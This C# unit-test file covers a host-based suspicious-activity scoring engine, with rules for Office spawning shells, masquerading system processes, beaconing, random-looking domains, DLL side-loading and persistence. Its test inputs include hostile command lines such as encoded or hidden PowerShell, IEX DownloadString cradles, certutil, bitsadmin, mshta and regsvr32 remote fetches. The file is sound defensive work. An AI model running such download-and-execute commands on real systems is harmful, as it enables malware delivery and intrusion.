using Srv.Core.Scoring;
using R = Srv.Core.Scoring.SuspectRules;

namespace Srv.Core.Tests;

public class SuspectActivityTests
{
    private static readonly DateTime Now = new(2026, 12, 4, 8, 0, 0, DateTimeKind.Utc);

    private static IReadOnlyList<Suspect> Score(ActivityInput activity, params FileEvidence[] files) =>
        SuspectEngine.Score(new ScoringInput(
            files.ToDictionary(f => f.Path, StringComparer.OrdinalIgnoreCase), [],
            new Dictionary<string, string>(), new HashSet<string>(), new Dictionary<string, int>(), SuspectWhitelist.Empty, Now) { Activity = activity });

    private static ActivityInput Procs(params ProcessFact[] p) => new(p, [], [], [], []);

    private static ProcessFact Start(long key, long? parent, string image, string? cmd = null) => new(Now, "start", key, parent, image, cmd);

    private static FileEvidence File(string path, string sig, string? signer = null) =>
        new(path, true, sig, signer, null, null, null, null, null, null, null, null, null);

    [Fact]
    public void Office_starting_a_shell()
    {
        var s = Assert.Single(Score(Procs(
            Start(1, null, @"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"),
            Start(2, 1, @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell -nop -c whoami"))));
        Assert.Equal(("process", "WINWORD.EXE → powershell.exe", R.ProcOfficeSpawnShell), (s.Subject, s.Name, s.Hits.Single().Rule));
        Assert.Equal(Now, s.TimeUtc);
        Assert.Empty(Score(Procs(Start(1, null, @"C:\Windows\explorer.exe"), Start(2, 1, @"C:\Windows\System32\cmd.exe"))));
    }

    [Theory]
    [InlineData("powershell.exe -NoP -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBi", "-enc")]
    [InlineData("powershell -EncodedCommand ZQB4AGkAdAA=", "-enc")]
    [InlineData("powershell -w hidden -c calc", "-w hidden")]
    [InlineData("powershell -WindowStyle Hidden -File x.ps1", "-w hidden")]
    [InlineData("powershell IEX (New-Object Net.WebClient).DownloadString('http://x')", "DownloadString")]
    [InlineData("certutil.exe -urlcache -split -f http://x/a.exe a.exe", "certutil -urlcache")]
    [InlineData("bitsadmin /transfer j http://x/a.exe C:\\a.exe", "bitsadmin /transfer")]
    [InlineData("mshta.exe https://x/a.hta", "mshta http")]
    [InlineData("regsvr32 /s /n /u /i:http://x/a.sct scrobj.dll", "regsvr32 /i:http")]
    [InlineData("[System.Convert]::FromBase64String($a)", "FromBase64String")]
    public void Suspicious_command_lines(string command, string name) => Assert.Contains(name, SuspiciousCommand(command));

    [Theory]
    [InlineData("C:\\Windows\\System32\\svchost.exe -k netsvcs -p")]
    [InlineData("\"C:\\Program Files\\Git\\bin\\git.exe\" log -e --encoding=utf8")]
    [InlineData("powershell.exe -ExecutionPolicy RemoteSigned -File C:\\scripts\\backup.ps1")]
    [InlineData("code --enable-features=x")]
    public void Ordinary_command_lines(string command) => Assert.Empty(SuspiciousCommand(command));

    private static IReadOnlyList<string> SuspiciousCommand(string c) => SuspectEngine.SuspiciousCommand(c);

    [Fact]
    public void Process_command_line_and_system_process_parents()
    {
        var all = Score(Procs(
            Start(1, null, @"C:\Windows\System32\wininit.exe"),
            Start(2, 1, @"C:\Windows\System32\lsass.exe"),
            Start(3, null, @"C:\Windows\System32\services.exe"),
            Start(4, 3, @"C:\Windows\System32\svchost.exe", "svchost.exe -k netsvcs"),
            Start(5, null, @"C:\Users\bob\x.exe"),
            Start(6, 5, @"C:\Windows\System32\svchost.exe", "svchost.exe"),
            Start(7, 5, @"C:\Windows\System32\lsass.exe"),
            Start(8, 5, @"C:\Windows\System32\cmd.exe", "cmd /c certutil -urlcache -f http://x/a a")));
        Assert.Equal(["proc:6", "proc:7", "proc:8"], all.Select(s => s.Id).Order().ToArray());
        Assert.Equal(R.MasqSysprocParent, all.Single(s => s.Id == "proc:6").Hits.Single().Rule);
        Assert.Equal(R.CmdSuspicious, all.Single(s => s.Id == "proc:8").Hits.Single().Rule);
        Assert.Contains(all.Single(s => s.Id == "proc:7").Hits, h => h.Evidence.Any(e => e.Field == "instances" && e.Value == "2"));
    }

    [Fact]
    public void Beacons_direct_ips_and_random_domains()
    {
        var app = @"C:\Users\bob\AppData\Local\x\x.exe";
        var all = Score(new ActivityInput([],
            [new(app, "203.0.113.7", 443, 3), new(app, "192.168.1.1", 80, 1), new(app, "93.184.216.34", 443, 2)],
            [new(app, "example.com", ["93.184.216.34"]), new(app, "203.0.113.7", ["203.0.113.7"]), new(app, "qxkzvbwrtplmnd.com", []), new(app, "www.microsoft.com", [])],
            [new(Now, app, "203.0.113.7", 443, 12, 60, 1.5), new(Now, app, "198.51.100.1", 443, 12, 60, 30)],
            []));
        var s = Assert.Single(all);
        Assert.Equal([R.NetBeacon, R.NetDgaLike, R.NetDirectIp], s.Hits.Select(h => h.Rule).Order().ToArray());
        Assert.Contains("203.0.113.7:443", s.Hits.Single(h => h.Rule == R.NetDirectIp).Evidence[0].Value);
        Assert.DoesNotContain("93.184.216.34", s.Hits.Single(h => h.Rule == R.NetDirectIp).Evidence[0].Value);
    }

    [Theory]
    [InlineData("qxkzvbwrtplmnd.com", true)]
    [InlineData("a8x7k2m9q4z1w5.net", true)]
    [InlineData("xkqzvbwrtplmnd.com.cn", true)]
    [InlineData("www.microsoft.com", false)]
    [InlineData("login.microsoftonline.com", false)]
    [InlineData("d1a2b3c4.cloudfront.net", false)]
    [InlineData("settings-win.data.microsoft.com", false)]
    [InlineData("internationalization.example.org", false)]
    [InlineData("1.0.168.192.in-addr.arpa", false)]
    public void Random_looking_domains(string name, bool dga) => Assert.Equal(dga, SuspectEngine.DgaLike(name));

    [Theory]
    [InlineData("8.8.8.8", true)]
    [InlineData("10.0.0.1", false)]
    [InlineData("172.20.1.1", false)]
    [InlineData("192.168.0.1", false)]
    [InlineData("169.254.1.1", false)]
    [InlineData("224.0.0.251", false)]
    [InlineData("::1", false)]
    [InlineData("fe80::1", false)]
    [InlineData("2606:4700::1111", true)]
    [InlineData("not-an-ip", false)]
    public void Public_addresses(string ip, bool pub) => Assert.Equal(pub, SuspectEngine.IsPublic(ip));

    [Fact]
    public void Side_loading_needs_a_signed_host_and_an_unsigned_dll()
    {
        var host = @"C:\Program Files\Vendor\app.exe";
        var dll = @"C:\Program Files\Vendor\version.dll";
        var load = new ActivityInput([], [], [], [], [new(Now, host, dll)]);
        var s = Assert.Single(Score(load, File(host, "valid", "Vendor"), File(dll, "unsigned")));
        Assert.Equal((dll, R.SideloadUnsignedSysdll), (s.Path, s.Hits.Single().Rule));
        Assert.Empty(Score(load, File(host, "valid", "Vendor"), File(dll, "valid", "Microsoft Windows")));
        Assert.Empty(Score(load, File(host, "unsigned"), File(dll, "unsigned")));
    }

    [Fact]
    public void Persistence_command_line_is_checked_too()
    {
        var item = new InventoryItem(InventoryKind.Startup, "k", "k", "powershell -w hidden -c iex(gc a.txt)", null, null, null) { Enabled = true };
        var all = SuspectEngine.Score(new ScoringInput(new Dictionary<string, FileEvidence>(), [new PersistenceFact(item, Now, false)],
            new Dictionary<string, string>(), new HashSet<string>(), new Dictionary<string, int>(), SuspectWhitelist.Empty, Now));
        Assert.Contains(all.Single().Hits, h => h.Rule == R.CmdSuspicious);
    }
}
